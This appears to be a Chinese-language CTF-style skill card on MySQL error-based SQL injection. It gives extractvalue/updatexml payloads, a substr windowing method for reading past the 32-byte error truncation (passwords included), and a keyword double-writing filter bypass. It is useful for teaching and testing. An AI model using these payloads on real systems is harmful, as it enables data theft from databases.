---
id: extractvalue-32byte-truncation-substr-windowing
name: 报错注入 extractvalue 回显被截断 32 字节：先 length() 再 substr 分段，别误判 right() 失效
description: extractvalue/updatexml 报错文本被 MySQL 截断到 32 字节，导致 right()/mid() 看似失效；正确做法是先 length() 量长度，再用 substr 以 30 字节窗口分段读并用 right() 校验尾部。
tags: [web, harvested]
stage: search
domain: [web]
phase: expert
source: harvested
imported_at: 2026-12-03
---

# 报错注入 extractvalue 回显被截断 32 字节：先 length() 再 substr 分段，别误判 right() 失效

## 触发信号
- 报错注入可用：`extractvalue(1,concat(0x7e,(select ...)))` 回显 `XPATH syntax error: '~<内容>'`。
- 但读出来的值**总是被砍在固定长度**：`group_concat(table_name)` 只回显前 32 个字符，`right(pwd,40)` 也只回显 32 个字符，且**看不到结尾**。
- 于是误判成「值本身就这么长」或「`right()` 没生效」，反复换 `right`/`mid`/`substr` 却始终拿不到尾部。

## 根因
`extractvalue`/`updatexml` 的报错文本被 MySQL 截断到 **32 字节**（`XPATH syntax error: '...'` 里引号内最多 32 字符）。这是**回显通道**的限制，不是查询结果的限制——`right(x,40)` 确实返回了 40 字符，只是报错只显示前 32 个。

## 步骤
1. **先量长度**，别猜：`extractvalue(1,concat(0x7e,(select length(<目标表达式>))))` → 得到真实长度 L。
2. **按 32 字节窗口分段读**，每段用 `substr` 且**留出余量**（用 30 而非 32，避免边界字符被截）：
   ```
   substr((select <expr>), 1, 30)
   substr((select <expr>), 31, 30)
   substr((select <expr>), 61, 30)
   ```
   拼接时注意窗口重叠 1 字符，去重后再拼。
3. **尾部单独确认**：`right((select <expr>), 30)` 一次拿到最后 30 字符，与分段结果比对，确认没有漏读中间段。
4. **`group_concat` 结果超长时**：先 `select length(group_concat(...))`，再对 `group_concat` 整体做 `substr` 分段；或加 `limit 0,1` 逐行读，避免一次拼太长。
5. **`updatexml` 同理**（也是 32 字节），两者可互为备份：一个被过滤时换另一个。
6. 若报错通道被彻底封死，退回 union 回显（无长度限制）或时间盲注。

## 证据
- `extractvalue(1,concat(0x7e,(select database())))` → `XPATH syntax error: '~geek'`（短值完整）。
- `extractvalue(1,concat(0x7e,(select right(password,40) from ...)))` → 只回显 32 字符，且**开头不是** `right()` 应有的尾部 → 证明是回显截断而非函数失效。
- `length(password)` 返回真实长度（如 45），与「32 字符回显」矛盾 → 确认截断点在报错通道。
- 用 `substr(...,1,30)` + `substr(...,31,30)` 两段拼出完整值，与 `right(...,30)` 的尾部一致。

## 坑
- **别把 32 当成值的长度**：这是最容易卡死的地方——看到 32 字符就以为读完了，实际后面还有。**先 `length()` 再分段**是唯一可靠顺序。
- **`right()`/`mid()` 不是没用，是被回显砍了**：它们返回正确结果，只是报错只显示前 32 字符。不要因为「`right` 看起来没生效」就换函数。
- **窗口别正好取 32**：`XPATH syntax error: '` 前缀和结尾引号会挤占空间，取 30 更稳；取 32 时最后一个字符可能丢失。
- **`concat(0x7e, ...)` 的 `~` 前缀占 1 字符**，若同时拼了后缀 `0x7e`，可用空间进一步减少，分段窗口要相应缩小。
- **`group_concat` 默认长度上限 1024**（`group_concat_max_len`），超长会被静默截断；读大结果前先 `select @@group_concat_max_len`，必要时用 `limit` 分批。
- 报错注入的 payload 里若 `or`/`and` 被删除型过滤命中，`information_schema`、`order` 等标识符要双写（`infoorrmation_schema`），否则报的是语法错而不是 XPATH 错，容易误判成「报错注入失效」。
